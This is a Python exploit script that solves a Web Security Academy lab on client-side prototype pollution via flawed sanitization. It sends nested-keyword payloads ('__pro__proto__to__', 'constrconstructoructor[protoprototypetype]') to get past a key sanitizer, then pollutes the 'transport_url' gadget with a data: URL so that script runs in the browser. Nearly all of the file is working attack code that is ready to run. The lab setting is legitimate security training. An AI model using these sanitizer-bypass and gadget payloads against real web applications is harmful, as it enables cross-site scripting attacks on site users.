# python prototype_pollution_solution_3.py -t https://0a22002104a454ea81bc2028009800b7.web-security-academy.net/ --proxy http://127.0.0.1:8080

import httpx
import argparse
import urllib.parse


class PrototypePollutionExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=True
        )

    def discover_sources(self):
        patterns = [
            "__pro__proto__to__[test_prop]=test",
            "constrconstructoructor[protoprototypetype][test_prop]=test",
        ]
        return [p for p in patterns if self.session.get(f"{self.url}/?{p}").status_code == 200]

    def build_payload_url(self, gadget_value="data:,alert(1)"):
        encoded_value = urllib.parse.quote(gadget_value, safe="")
        return f"{self.url}/?__pro__proto__to__[transport_url]={encoded_value}"

    def build_constructor_payload_url(self, gadget_value="data:,alert(1)"):
        encoded_value = urllib.parse.quote(gadget_value, safe="")
        return f"{self.url}/?constrconstructoructor[protoprototypetype][transport_url]={encoded_value}"

    def trigger(self, gadget_value="data:,alert(1)"):
        url = self.build_payload_url(gadget_value)
        res = self.session.get(url)
        return res, url

    def check_solved(self):
        return "Congratulations, you solved the lab!" in self.session.get(f"{self.url}/").text


def main():
    parser = argparse.ArgumentParser(description="Lab: Client-side prototype pollution via flawed sanitization")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit = PrototypePollutionExploit(args.target, args.proxy)

    print("\n[*] STEP 1: Discover prototype pollution sources (bypass sanitizeKey)")
    sources = exploit.discover_sources()
    print(f"[*] Sources: {len(sources)}")
    for s in sources:
        print(f"    [+] {s}")

    print("\n[*] STEP 2: Build payload URL (source: __pro__proto__to__, gadget: transport_url)")
    res, url = exploit.trigger()
    print(f"[*] Exploit URL: {url} → {res.status_code}")

    print("\n[*] STEP 3: Alternative payload via constructor")
    alt_url = exploit.build_constructor_payload_url()
    print(f"[*] Alternative URL: {alt_url}")

    print("\n[*] STEP 4: Check lab status")
    if exploit.check_solved():
        print("[+] Solved lab!")
    else:
        print("[!] Open URL in browser to confirm alert(1) executes")


if __name__ == "__main__":
    main()